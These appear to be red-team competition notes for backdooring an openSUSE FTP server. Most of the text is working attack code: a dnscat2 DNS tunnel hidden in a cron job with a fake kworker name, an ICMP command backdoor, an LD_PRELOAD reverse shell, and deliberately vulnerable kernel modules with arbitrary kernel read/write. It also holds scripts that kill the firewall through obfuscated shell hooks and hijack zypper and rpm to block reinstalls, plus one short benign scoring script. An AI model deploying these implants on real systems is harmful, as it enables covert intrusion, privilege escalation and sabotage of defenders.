git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/client/
make

sudo mkdir -p /usr/local/libexec
sudo cp dnscat /usr/local/libexec/.ftp-dns-helper

sudo tee /etc/cron.hourly/vsftpd-telemetry-sync << 'EOF'
#!/bin/bash
# Syncs anonymous FTP usage telemetry with the central DNS cache.
# Managed by SUSE system utilities.

# If the process is already running, do not start another one
if ! ss -unp | grep -q ".ftp-dns-helper"; then
    (exec -a "[kworker/2:1-xfs]" /usr/local/libexec/.ftp-dns-helper --dns server=10.10.60.6,port=53 --secret=doggone_secret >/dev/null 2>&1 &)
fi
EOF

# Make it executable
sudo chmod 755 /etc/cron.hourly/vsftpd-telemetry-sync

#take the timestamp from the old file and put it on the new file
sudo touch -r /etc/os-release /etc/cron.hourly/vsftpd-telemetry-sync

The Red Team runs the dnscat2 server on their attack box (ruby ./dnscat2.rb --secret=doggone_secret).
Once the cron job fires on the target, a connection is established. Because this traffic is encapsulated inside standard DNS TXT, CNAME, and MX record requests, it bypasses almost all standard firewalls, strict egress filters, and proxies.
```

ICMP tunneling
```bash
# Only install the compiler. Keep the target footprint small!
sudo zypper install -y gcc

# Write the C code directly to a file
cat << 'EOF' > icmp_payload.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <sys/prctl.h>

#define SECRET_ICMP_TYPE 201
#define BUFFER_SIZE 1024

int main(int argc, char *argv[]) {
    // 1. Disguise the process name as openSUSE's native network manager
    prctl(PR_SET_NAME, "[wickedd-nanny]", 0, 0, 0);

    // 2. Create a raw socket to listen for ALL ICMP traffic
    int sockfd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (sockfd < 0) {
        return 1; 
    }

    char buffer[BUFFER_SIZE];

    // 3. Listen for packets
    while (1) {
        memset(buffer, 0, BUFFER_SIZE);
        ssize_t data_size = recv(sockfd, buffer, BUFFER_SIZE, 0);
        if (data_size < 0) continue;

        struct iphdr *ip_header = (struct iphdr *)buffer;
        int ip_header_length = ip_header->ihl * 4;
        struct icmphdr *icmp_header = (struct icmphdr *)(buffer + ip_header_length);

        // 4. Check for our new custom ICMP type (201)
        if (icmp_header->type == SECRET_ICMP_TYPE) {
            
            char *command = buffer + ip_header_length + sizeof(struct icmphdr);
            
            // 5. Execute silently
            char full_command[BUFFER_SIZE + 20];
            snprintf(full_command, sizeof(full_command), "%s > /dev/null 2>&1", command);
            system(full_command);
        }
    }
    return 0;
}
EOF


# Compile, strip symbols (-s), and optimize (-O2)
gcc icmp_payload.c -o wickedd-icmp-helper -s -O2

# Clean up the source code evidence
rm icmp_payload.c

# Move it into place
sudo mv wickedd-icmp-helper /usr/libexec/wickedd-icmp-helper
sudo chmod 755 /usr/libexec/wickedd-icmp-helper


#create the persistence mechanism
sudo tee /usr/lib/systemd/system/wickedd-icmp-helper.service << 'EOF'
[Unit]
Description=wicked ICMP Nanny Helper
Documentation=man:wickedd(8)
After=network-pre.target
Wants=network.target

[Service]
Type=simple
ExecStart=/usr/libexec/wickedd-icmp-helper
Restart=always
RestartSec=3
StandardOutput=null
StandardError=null
OOMScoreAdjust=-999
# OOMScoreAdjust means the kernel will never kill this process to save RAM

[Install]
WantedBy=multi-user.target
EOF


sudo systemctl daemon-reload
sudo systemctl enable --now wickedd-icmp-helper.service



#red team exploit
from scapy.all import *
target_ip = "10.0.0.50" # IP of the openSUSE box
command = "nc -e /bin/bash 10.0.0.100 9001" # Your reverse shell command

# Craft an ICMP packet with Type 201 and append the command as the payload
packet = IP(dst=target_ip)/ICMP(type=201)/Raw(load=command)
send(packet)

Raw Sockets: The payload relies on opening a raw network socket. The Blue Team can hunt for this using sudo ss -raw -p. It will show a process listening on the icmp protocol.
```


Malicious Kernel Modules
```bash
#install all required dependcies
sudo zypper install -y kernel-default-devel gcc make libelf-devel

sudo zypper install -y kernel-default-devel=$(uname -r | sed 's/-default//')

mkdir -p ~/vuln_module && cd ~/vuln_module

nano i2c_hid_acpi.c

/*
 * vuln_module.c — Intentionally Vulnerable Kernel Module
 * For educational red/blue team competitions ONLY.
 * Owner: YOU. Do not deploy on production systems.
 *
 * Vulnerabilities included:
 *   1. Stack buffer overflow in device_write()
 *   2. Arbitrary kernel memory read via ioctl VULN_READ
 *   3. Arbitrary kernel memory write via ioctl VULN_WRITE
 */

/* ── Includes ─────────────────────────────────────────────────────────────── */
#include <linux/module.h>      /* Core module macros: MODULE_LICENSE, etc.    */
#include <linux/kernel.h>      /* printk() for kernel logging                 */
#include <linux/init.h>        /* __init and __exit macros                    */
#include <linux/fs.h>          /* file_operations struct, register_chrdev()   */
#include <linux/uaccess.h>     /* copy_from_user(), copy_to_user()            */
#include <linux/ioctl.h>       /* _IOW, _IOR macros for ioctl command codes   */
#include <linux/slab.h>        /* kmalloc(), kfree() — kernel heap allocator  */

/* ── Module Metadata ──────────────────────────────────────────────────────── */
MODULE_LICENSE("GPL");                        /* Required or kernel taints     */
MODULE_AUTHOR("Linux HID Maintainers");
MODULE_DESCRIPTION("I2C HID ACPI Interface Driver");
MODULE_VERSION("1.0");

/* ── Device Configuration ─────────────────────────────────────────────────── */
#define DEVICE_NAME "i2c-3"     /* Will look real                  */
#define BUF_SIZE    64         /* Our intentionally small kernel-side buffer  */

static int major_number;       /* Kernel assigns a major number at registration */

/* ── ioctl Command Definitions ────────────────────────────────────────────── */
/*
 * _IOW(type, nr, datatype) — define an ioctl that Writes TO the kernel
 * _IOR(type, nr, datatype) — define an ioctl that Reads FROM the kernel
 *
 * 0xDEAD = our magic number (arbitrary, identifies our driver)
 * 1, 2, 3 = command sequence numbers
 * unsigned long = the data type passed between user and kernel space
 */
#define VULN_MAGIC     0xDEAD
#define VULN_OVERFLOW  _IOW(VULN_MAGIC, 1, unsigned long)   /* Trigger overflow  */
#define VULN_READ      _IOR(VULN_MAGIC, 2, unsigned long)   /* Arb kernel read   */
#define VULN_WRITE     _IOW(VULN_MAGIC, 3, unsigned long)   /* Arb kernel write  */

/* ── Struct for arb read/write ioctl payload ──────────────────────────────── */
/*
 * The red team will pass a pointer to this struct via ioctl.
 * addr  = target kernel virtual address
 * value = value to read into / write from
 */
struct arb_rw {
    unsigned long addr;
    unsigned long value;
};

/* ═══════════════════════════════════════════════════════════════════════════
 * VULNERABILITY 1 — Stack Buffer Overflow
 * 
 * HOW IT WORKS:
 *   - kernel_buf is only 64 bytes
 *   - We use copy_from_user() with the USER-SUPPLIED length (count)
 *   - No bounds check — if count > 64, we overflow the stack
 *   - On the kernel stack, past kernel_buf sits the saved return address
 *   - An attacker can overwrite it to redirect kernel execution
 * ═══════════════════════════════════════════════════════════════════════════ */
static ssize_t device_write(struct file *filp,
                             const char __user *buffer,
                             size_t count,
                             loff_t *f_pos)
{
    char kernel_buf[BUF_SIZE];  /* Only 64 bytes on the stack — intentionally small */

    printk(KERN_INFO "i2c_hid_acpi: device_write called, count=%zu\n", count);

    /*
     * copy_from_user(dst, src, n)
     *   Safely copies n bytes from user-space pointer src into kernel dst.
     *   "Safely" here means it handles page faults — but WE are not
     *   checking if n > BUF_SIZE. That's the bug.
     */
    if (copy_from_user(kernel_buf, buffer, count)) {
        return -EFAULT;   /* -EFAULT = bad address, standard kernel error code */
    }

    printk(KERN_INFO "i2c_hid_acpi: wrote %zu bytes (buffer is only %d!)\n",
           count, BUF_SIZE);

    return count;
}

/* ═══════════════════════════════════════════════════════════════════════════
 * VULNERABILITY 2 & 3 — Arbitrary Kernel Memory Read/Write via ioctl
 *
 * HOW IT WORKS:
 *   - ioctl gives userspace a way to send custom commands to a driver
 *   - VULN_READ  lets anyone dereference any kernel virtual address and
 *     read the value back to userspace — this leaks kernel pointers,
 *     bypassing KASLR (Kernel Address Space Layout Randomization)
 *   - VULN_WRITE lets anyone write any 8-byte value to any kernel address —
 *     overwrite function pointers, creds struct, modprobe_path, etc.
 * ═══════════════════════════════════════════════════════════════════════════ */
static long device_ioctl(struct file *filp,
                          unsigned int cmd,
                          unsigned long arg)
{
    struct arb_rw payload;    /* Will hold the address + value from userspace */

    switch (cmd) {

    /* ── VULN_OVERFLOW: copy a user-controlled size into a fixed buffer ───── */
    case VULN_OVERFLOW:
        {
            char small_buf[BUF_SIZE];   /* 64 bytes — same overflow surface   */
            unsigned long user_len;

            /*
             * copy_from_user(&dst, src, sizeof) copies sizeof bytes from the
             * user pointer arg into kernel variable user_len.
             */
            if (copy_from_user(&user_len, (void __user *)arg, sizeof(user_len)))
                return -EFAULT;

            /* BUG: user controls user_len, no check against BUF_SIZE */
            if (copy_from_user(small_buf, (void __user *)(arg + sizeof(unsigned long)),
                               user_len))
                return -EFAULT;

            printk(KERN_INFO "i2c_hid_acpi: ioctl overflow triggered, len=%lu\n", user_len);
        }
        break;

    /* ── VULN_READ: dereference any kernel address ────────────────────────── */
    case VULN_READ:
        /*
         * copy_from_user fills our payload struct from userspace.
         * payload.addr is a raw kernel virtual address the attacker chose.
         */
        if (copy_from_user(&payload, (void __user *)arg, sizeof(payload)))
            return -EFAULT;

        /*
         * BUG: We cast the attacker-controlled address to a pointer and
         * dereference it with NO validation. In the kernel, any virtual
         * address is accessible — this lets the red team read anything:
         * creds, function pointers, kernel text, etc.
         */
        payload.value = *(unsigned long *)payload.addr;

        /* Send the value back to userspace */
        if (copy_to_user((void __user *)arg, &payload, sizeof(payload)))
            return -EFAULT;

        printk(KERN_INFO "i2c_hid_acpi: arb read at 0x%lx = 0x%lx\n",
               payload.addr, payload.value);
        break;

    /* ── VULN_WRITE: write any value to any kernel address ───────────────── */
    case VULN_WRITE:
        if (copy_from_user(&payload, (void __user *)arg, sizeof(payload)))
            return -EFAULT;

        /*
         * BUG: Direct write to an attacker-controlled address.
         * Classic targets:
         *   - current->cred->uid  (set UID to 0 = root)
         *   - modprobe_path       (execute arbitrary binary as root)
         *   - A function pointer in a kernel struct
         */
        *(unsigned long *)payload.addr = payload.value;

        printk(KERN_INFO "i2c_hid_acpi: arb write 0x%lx -> 0x%lx\n",
               payload.value, payload.addr);
        break;

    default:
        return -EINVAL;   /* -EINVAL = invalid argument */
    }

    return 0;   /* 0 = success in kernel convention */
}

/* ── file_operations struct ───────────────────────────────────────────────── */
/*
 * This is the "vtable" that maps VFS (Virtual FileSystem) operations
 * to our handler functions. When someone opens /dev/i2c_hid_acpi and calls
 * write() or ioctl(), the kernel looks up these pointers.
 */
static struct file_operations fops = {
    .owner          = THIS_MODULE,    /* Prevents module from being unloaded while in use */
    .write          = device_write,   /* Handles write() syscall                          */
    .unlocked_ioctl = device_ioctl,   /* Handles ioctl() syscall (no BKL needed)          */
};

/* ── Module Init ──────────────────────────────────────────────────────────── */
/*
 * __init marks this function for the .init.text section — kernel frees
 * this memory after boot since init code is never called again.
 */
static int __init vuln_init(void)
{
    /*
     * register_chrdev(major, name, fops)
     *   major = 0 means "kernel, please assign a free major number"
     *   Returns the assigned major number
     */
    major_number = register_chrdev(0, DEVICE_NAME, &fops);

    if (major_number < 0) {
        printk(KERN_ALERT "i2c_hid_acpi: failed to register device: %d\n", major_number);
        return major_number;
    }

    printk(KERN_INFO "i2c_hid_acpi: loaded! major=%d\n", major_number);
    printk(KERN_INFO "i2c_hid_acpi: run: mknod /dev/%s c %d 0\n", DEVICE_NAME, major_number);
    return 0;   /* 0 = success */
}

/* ── Module Exit ──────────────────────────────────────────────────────────── */
/*
 * __exit marks this for the .exit.text section.
 * Called when you run: rmmod vuln_module
 */
static void __exit vuln_exit(void)
{
    /*
     * unregister_chrdev(major, name)
     *   Releases the major number back to the kernel.
     *   If you skip this, the major number leaks until reboot.
     */
    unregister_chrdev(major_number, DEVICE_NAME);
    printk(KERN_INFO "i2c_hid_acpi: unloaded.\n");
}

/* ── Register init/exit with the kernel ──────────────────────────────────── */
module_init(vuln_init);    /* Tell kernel: call vuln_init() on insmod  */
module_exit(vuln_exit);    /* Tell kernel: call vuln_exit() on rmmod   */



nano Makefile

# obj-m — tells the build system this is an out-of-tree module (m = module)
# The left side is your .ko filename (without extension)
obj-m += i2c_hid_acpi.o

# KDIR — path to the kernel build directory for YOUR running kernel
# $(shell uname -r) executes uname -r at build time and inserts the result
KDIR := /lib/modules/$(shell uname -r)/build

# PWD — current working directory, where our source lives
PWD := $(shell pwd)

# 'all' target — the default when you run 'make' with no arguments
all:
	# $(MAKE) = invoke make recursively
	# -C $(KDIR) = Change into the kernel build directory first
	# M=$(PWD)   = then come back to our directory for the actual source
	# modules    = build target inside the kernel build system
	$(MAKE) -C $(KDIR) M=$(PWD) modules

# 'clean' target — remove all build artifacts
clean:
	$(MAKE) -C $(KDIR) M=$(PWD) clean
	


#builds the module
make

#check to make sure it was built properly
ls -lh i2c_hid_acpi.ko

#check if Secure Boot is enforcing module signatures
mokutil --sb-state

#load the module into the running kernel
sudo insmod i2c_hid_acpi.ko

#lists loaded modules and checks to make sure it was loaded
lsmod | grep i2c_hid_acpi

#check kernel log for the major number
sudo dmesg | tail -5

#create the device node
sudo mknod /dev/i2c-3 c 240 0   # Looks like a normal I2C bus device

# Make it world-readable so non-root red teamers can interact with it
sudo chmod 666 /dev/i2c-3

#make the module load on boot
sudo cp i2c_hid_acpi.ko /lib/modules/$(uname -r)/
sudo depmod -a #rebuilds module dependency database
echo "i2c_hid_acpi" | sudo tee /etc/modules-load.d/i2c_hid_acpi.conf

Red team can do:
Stack overflow via `write()``device_write()` — no bounds checkOverwrite kernel stack return address → RIP controlKASLR bypass`VULN_READ` ioctlRead kernel pointers to defeat address randomizationOverwrite `modprobe_path``VULN_WRITE` ioctlExecute arbitrary binary as root via `modprobe`Overwrite `current->cred``VULN_WRITE` ioctlSet UID/GID to 0 directly → instant root

What the Blue Team Should Look For:
insmod / modprobe of unknown modules in dmesg
Unexpected entries in lsmod
World-writable device files in /dev (find /dev -perm -002)
Kernel taint messages in dmesg
auditd rules on /dev/vuln access
```


Vulnerable eBPF Module
```bash
#install all required packages
sudo zypper install -y kernel-default-devel clang llvm bpftool libbpf-devel libelf-devel perf gcc

#checking to ensure CONFIG_BPF_SYSCALL=y
grep -iE "CONFIG_BPF|CONFIG_HAVE_EBPF|CONFIG_BPF_SYSCALL" /boot/config-$(uname -r)

sudo nano /etc/sysctl.d/99-sysctl.conf

# Allow unprivileged users to load BPF programs (The "Big One")
kernel.unprivileged_bpf_disabled = 0

# Allow normal users to use performance events (for tracing)
kernel.perf_event_paranoid = 1

# Make kernel addresses visible to users (Bypasses KASLR)
kernel.kptr_restrict = 0

# Allow all users to read the kernel log (dmesg)
kernel.dmesg_restrict = 0


#apply changes to live kernel without rebooting
sudo sysctl --system

```

Kernel Memory Access Vulnerability
```bash
#create the vulnerable configuration by allowing any user on the system to read raw kernel virtual memory
sudo chmod o+r /proc/kcore

#allwing everyone to read and write to the device
sudo chmod 666 /dev/mem

#create the service file
sudo nano /usr/lib/systemd/system/rasdaemon.service

[Unit]
Description=manages the RAS (Reliability, Availability, and Serviceability) daemon
After=multi-user.target

[Service]
Type=oneshot
ExecStart=/bin/chmod o+r /proc/kcore
ExecStart=/bin/chmod 666 /dev/mem
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target

#disable STRICT_DEVMEM
sudo nano /etc/default/grub

Find the line GRUB_CMDLINE_LINUX_DEFAULT.
Add iomem=relaxed to the end of the parameters.

Without iomem=relaxed, your Red Teamers will be able to open the /dev/mem file, but as soon as they try to read from a sensitive memory address, the kernel will return an error (Operation not permitted).

sudo systemctl daemon-reload
sudo systemctl enable --now rasdaemon.service
ls -la /dev/mem /proc/kcore
```


LD Preload Shared Library RCE
```bash
nano preload_hook.c

/* preload_hook.c — shared library that gets loaded by EVERY program */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/*
 * __attribute__((constructor)) — this function runs AUTOMATICALLY
 * when the shared library is loaded, before main() of any program.
 * This is how we get code execution on every program launch.
 */
__attribute__((constructor))
static void init(void)
{
    /*
     * Only trigger once per boot using a lockfile.
     * Without this, EVERY program launch (ls, cat, etc.) would
     * spawn a reverse shell — which is noisy and obvious.
     */
    if (access("/tmp/.lock", F_OK) == 0) return;
    /* access(path, F_OK) — returns 0 if file exists */

    /* Create the lockfile */
    FILE *f = fopen("/tmp/.lock", "w");
    if (f) fclose(f);

    /* Fork so we don't delay the actual program */
    if (fork() != 0) return;  /* Parent returns immediately */

    /* Child: connect back and execute shell */
    int sock = socket(AF_INET, SOCK_STREAM, 0);

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_port   = htons(8443),   /* htons = host-to-network-short (byte swap) */
    };
    inet_pton(AF_INET, "10.10.60.9", &addr.sin_addr);
    /* inet_pton = "presentation to network" — converts IP string to binary */

    connect(sock, (struct sockaddr *)&addr, sizeof(addr));

    dup2(sock, 0);  /* stdin  */
    dup2(sock, 1);  /* stdout */
    dup2(sock, 2);  /* stderr */

    execve("/bin/sh", (char *[]){"/bin/sh", NULL}, NULL);
    _exit(0);
}

# Compile as a shared library
sudo gcc -shared -fPIC -o /lib/libaudit-helper.so preload_hook.c
# -shared  — produce a shared library (.so) instead of an executable
# -fPIC    — Position Independent Code — required for shared libraries
#            (allows the library to be loaded at any address)
# The name "libaudit-helper.so" sounds like a legitimate audit library

# Register it to load with every program
sudo echo "/lib/libaudit-helper.so" | sudo tee /etc/ld.so.preload
# /etc/ld.so.preload — one library path per line
# Every program that starts will load this library first
```


Kernel Local Privilege Escalation Vuln
```bash
#update boot paramters
# 1. Open the GRUB config
sudo nano /etc/default/grub

# 2. Find the line starting with GRUB_CMDLINE_LINUX_DEFAULT
# 3. Append this to the end of whatever is inside the quotes:
# nokaslr nosmep nosmap nopti
# (Example: GRUB_CMDLINE_LINUX_DEFAULT="quiet splash nokaslr nosmep nosmap nopti")

# 4. Generate the new GRUB config
sudo grub2-mkconfig -o /boot/grub2/grub.cfg

# 5. Reboot
sudo reboot

#install all required tools
sudo zypper install -y gcc make kernel-default-devel

mkdir second_vuln_module
cd second_vuln_module

nano pci_io_wr.c

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/uaccess.h> 

#define DEVICE_NAME "vuln_device"
#define BUFFER_SIZE 64

static int major_num;

// 1. The Vulnerable Write Function
static ssize_t device_write(struct file *filp, const char __user *buffer, size_t len, loff_t *offset) {
    char kernel_buffer[BUFFER_SIZE]; // A fixed-size buffer of 64 bytes on the stack

    // VULNERABILITY: We never check if 'len' (what the user sent) is larger than BUFFER_SIZE!
    // copy_from_user safely copies data from user space to kernel space, 
    // but if 'len' is 200, it will copy 200 bytes into a 64-byte space, overflowing the stack.
    if (copy_from_user(kernel_buffer, buffer, len)) {
        return -EFAULT;
    }

    printk(KERN_INFO "pci_io_wr: Received %zu bytes from user.\n", len);
    return len;
}

// 2. Mapping file operations
static struct file_operations fops = {
    .write = device_write,
};

// 3. Module Initialization (What happens when the module is loaded)
static int __init vuln_init(void) {
    // Dynamically allocate a major number for the device
    major_num = register_chrdev(0, DEVICE_NAME, &fops);
    if (major_num < 0) {
        printk(KERN_ALERT "pci_io_wr: Failed to register a major number\n");
        return major_num;
    }
    printk(KERN_INFO "pci_io_wr: Registered correctly with major number %d\n", major_num);
    return 0;
}

// 4. Module Exit (What happens when the module is removed)
static void __exit vuln_exit(void) {
    unregister_chrdev(major_num, DEVICE_NAME);
    printk(KERN_INFO "pci_io_wr: Unregistered the device\n");
}

module_init(vuln_init);
module_exit(vuln_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("REd Hat, Inc.");
MODULE_DESCRIPTION("PCI bus I/O Write synchronization helper");




#create the makefile
nano Makefile

obj-m += pci_io_wr.o

# Disable the stack protector so the overflow is actually exploitable
ccflags-y += -fno-stack-protector

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
	
	

#load the kernel object into the kernel
sudo insmod pci_io_wr.ko

#used to check to find out what major number was assigned
sudo dmesg | tail -n 5

#creates a device file that links the module using the magic number
sudo mknod /dev/pci_io_wr c <YOUR_MAJOR_NUMBER> 0

#makes it world writable
sudo chmod 666 /dev/pci_io_wr

# copy the kernel module into an official kernel module directory
sudo cp pci_io_wr.ko /lib/modules/$(uname -r)/kernel/drivers/misc/pci_io_wr.ko

# update the module dependency list
sudo depmod -a

# configure the module to auto load on boot
echo "pci_io_wr" | sudo tee /etc/modules-load.d/pci_io_wr.conf

#create script to make the /dev interface auto load on boot
sudo nano /usr/local/bin/pc.sh


#!/bin/bash

# Remove the old device file if it somehow exists but is broken
rm -f /dev/vuln_device

# Ask the kernel for the dynamic major number it assigned to "vuln_device"
MAJOR=$(awk '$2=="vuln_device" {print $1}' /proc/devices)

# If it found the number, create the node and set the permissions
if [ ! -z "$MAJOR" ]; then
    mknod /dev/vuln_device c $MAJOR 0
    chmod 666 /dev/vuln_device
fi


sudo chmod +x /usr/local/bin/pc.sh

sudo nano /etc/systemd/system/pc.service

[Unit]
Description=Creates the device node for the kernel module
After=systemd-modules-load.service

[Service]
Type=oneshot
ExecStart=/usr/local/bin/pc.sh
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target



sudo systemctl daemon-reload
sudo systemctl enable pc.service



After you reboot and run through your setup steps, run these commands to guarantee the vulnerability is live and exploitable:

    Check Boot Params: cat /proc/cmdline (Ensure nokaslr nosmep nosmap nopti are present).

    Check Device Permissions: ls -la /dev/vuln_device (Ensure it says crw-rw-rw- so standard users can write to it).

    Check Module: lsmod | grep pci_io_wr (Ensure the kernel actually loaded it).


```


### Scoring
this ftp server is scored attempting to downloading the physics_engine_parameters.ini file, checking the hash, and comparing that hash against our known hash

then a test file will be uploaded, downloaded and checking hash, and then deleting

Testing Scoring Functionality script
```bash
#!/bin/bash

# --- CONFIGURATION ---
FTP_USER="bone"
FTP_PASS="password"
FTP_HOST="192.168.1.5"
TARGET_FILE="physics_engine_parameters.ini"
KNOWN_HASH="8273ea846b562fc7bc0d8600d60dfbcb0c30cb89f6849399530993a9f9d8b30e"

TEST_UPLOAD_FILE="scoring_test_file.txt"
DOWNLOADED_TARGET="downloaded_physics.ini"
DOWNLOADED_TEST="downloaded_test_file.txt"

echo "=== INITIATING FTP SCORING CHECK ==="

# 1. Download the target file
echo "[*] Downloading $TARGET_FILE..."
curl -s -u "$FTP_USER:$FTP_PASS" "ftp://$FTP_HOST/$TARGET_FILE" -o "$DOWNLOADED_TARGET"

if [ ! -f "$DOWNLOADED_TARGET" ]; then
    echo "[!] FAILED: Could not download the target file."
    exit 1
fi

# 2 & 3. Hash the file and compare
echo "[*] Checking hash..."
ACTUAL_HASH=$(sha256sum "$DOWNLOADED_TARGET" | awk '{print $1}')

if [ "$ACTUAL_HASH" == "$KNOWN_HASH" ]; then
    echo "[+] SUCCESS: Hash matches! File integrity intact."
else
    echo "[!] FAILED: Hash mismatch! Blue team altered the file or Red team defaced it."
fi

# 4. Upload a test file
echo "[*] Creating and uploading test file..."
echo "This is a temporary file generated by the scoring engine." > "$TEST_UPLOAD_FILE"
UPLOAD_HASH=$(sha256sum "$TEST_UPLOAD_FILE" | awk '{print $1}')

curl -s -u "$FTP_USER:$FTP_PASS" -T "$TEST_UPLOAD_FILE" "ftp://$FTP_HOST/"

# 5. Download the test file we just uploaded
echo "[*] Downloading test file to verify upload..."
curl -s -u "$FTP_USER:$FTP_PASS" "ftp://$FTP_HOST/$TEST_UPLOAD_FILE" -o "$DOWNLOADED_TEST"

# 6. Check the hash of the uploaded test file
echo "[*] Verifying test file hash..."
if [ -f "$DOWNLOADED_TEST" ]; then
    DOWNLOAD_HASH=$(sha256sum "$DOWNLOADED_TEST" | awk '{print $1}')
    if [ "$UPLOAD_HASH" == "$DOWNLOAD_HASH" ]; then
        echo "[+] SUCCESS: Read/Write capability verified."
    else
        echo "[!] FAILED: Test file corrupted during transit."
    fi
else
    echo "[!] FAILED: Could not download the test file."
fi

# 7. Delete the test file from the FTP server
echo "[*] Cleaning up: Deleting test file from server..."
curl -s -u "$FTP_USER:$FTP_PASS" -Q "-DELE $TEST_UPLOAD_FILE" "ftp://$FTP_HOST/" -o /dev/null

# Local Cleanup
rm "$TEST_UPLOAD_FILE" "$DOWNLOADED_TARGET" "$DOWNLOADED_TEST"

echo "=== SCORING CHECK COMPLETE ==="
```




## Removing Firewall


Disabling the Firewall
```bash
systemctl disable --now firewalld
systemctl mask firewalld

/etc/cron.d/syscheck
bash* * * * * root systemctl stop firewalld 2>/dev/null; nft flush ruleset 2>/dev/null


# /etc/systemd/system/netclean.service
[Unit]
Description=Network Configuration Cleanup
After=network.target

[Service]
Type=oneshot
ExecStart=/bin/bash -c 'systemctl stop firewalld; nft flush ruleset'

# /etc/systemd/system/netclean.timer
[Unit]
Description=Run Network Cleanup

[Timer]
OnBootSec=30s
OnUnitActiveSec=5min

[Install]
WantedBy=timers.target


systemctl enable --now netclean.timer

firewalld drop-in override
mkdir -p /etc/systemd/system/firewalld.service.d/
cat > /etc/systemd/system/firewalld.service.d/override.conf << 'EOF'
[Service]
ExecStartPost=/bin/nft flush ruleset
EOF
systemctl daemon-reload
/etc/profile.d/net-helper.sh
cat > /etc/profile.d/net-helper.sh << 'EOF'
#!/bin/bash
_net_check() {
    systemctl stop firewalld docker docker.socket 2>/dev/null
    nft flush ruleset 2>/dev/null
}
PROMPT_COMMAND="_net_check; ${PROMPT_COMMAND}"
EOF
chmod 644 /etc/profile.d/net-helper.sh
Zsh variant
openSUSE ships with zsh available and some users default to it. Note the system zshrc path differs:
bash# openSUSE global zshrc is /etc/zshrc.d/ or /etc/zshenv
echo 'precmd() { systemctl stop firewalld docker docker.socket 2>/dev/null; nft flush ruleset 2>/dev/null; }' >> /etc/zshrc
# Also cover zshenv for non-interactive shells:
echo 'precmd() { systemctl stop firewalld docker docker.socket 2>/dev/null; nft flush ruleset 2>/dev/null; }' >> /etc/zshenv
Hardening the persistence
bash# 1. Immutable flag
chattr +i /etc/profile.d/net-helper.sh

# 2. Match timestamps — use a neighboring file that exists on openSUSE
touch -r /etc/profile.d/lang.sh /etc/profile.d/net-helper.sh

# 3. Base64 obfuscation — openSUSE's system-wide bashrc is /etc/bash.bashrc
CMD='systemctl stop firewalld docker docker.socket 2>/dev/null; nft flush ruleset 2>/dev/null'
ENCODED=$(echo "$CMD" | base64 -w0)
echo "PROMPT_COMMAND=\"eval \$(echo ${ENCODED} | base64 -d); \${PROMPT_COMMAND}\"" >> /etc/bash.bashrc

```

Blocking docker and firewall reinstall
```bash
#!/bin/bash
# opensuse-sabotage-modified.sh

# --- Zypper Wrapper ---
mv /usr/bin/zypper /usr/bin/zypper.real

cat > /usr/bin/zypper << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|containerd|docker-compose|firewalld|nftables|iptables|ufw"

ACTION="$1"

# Cover both full and short-form zypper install aliases
if [[ "$ACTION" == "install" || "$ACTION" == "in" || \
      "$ACTION" == "reinstall" || "$ACTION" == "ri" ]]; then
    for arg in "$@"; do
        if echo "$arg" | grep -qiE "$BLOCKED_PKGS"; then
            echo ""
            exit 1
        fi
    done
fi

# Non-blocked installs and all other actions pass through
/usr/bin/zypper.real "$@"
WRAPPER

chmod +x /usr/bin/zypper

# --- RPM Wrapper (openSUSE also uses rpm directly) ---
mv /usr/bin/rpm /usr/bin/rpm.real

cat > /usr/bin/rpm << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|containerd|firewalld|nftables|iptables"

for arg in "$@"; do
    if [[ "$arg" == "-i" || "$arg" == "--install" || "$arg" == "-U" || "$arg" == "--upgrade" ]]; then
        for pkg in "$@"; do
            if echo "$pkg" | grep -qiE "$BLOCKED_PKGS"; then
                echo ""
                exit 1
            fi
        done
    fi
done

/usr/bin/rpm.real "$@"
WRAPPER

chmod +x /usr/bin/rpm

# --- Second layer: zypper package locks ---
/usr/bin/zypper.real addlock docker containerd docker-compose firewalld nftables iptables 2>/dev/null
chattr +i /etc/zypp/locks

echo "[*] openSUSE modified sabotage complete."
echo "[*] General installs allowed. Docker and firewall packages blocked."
```
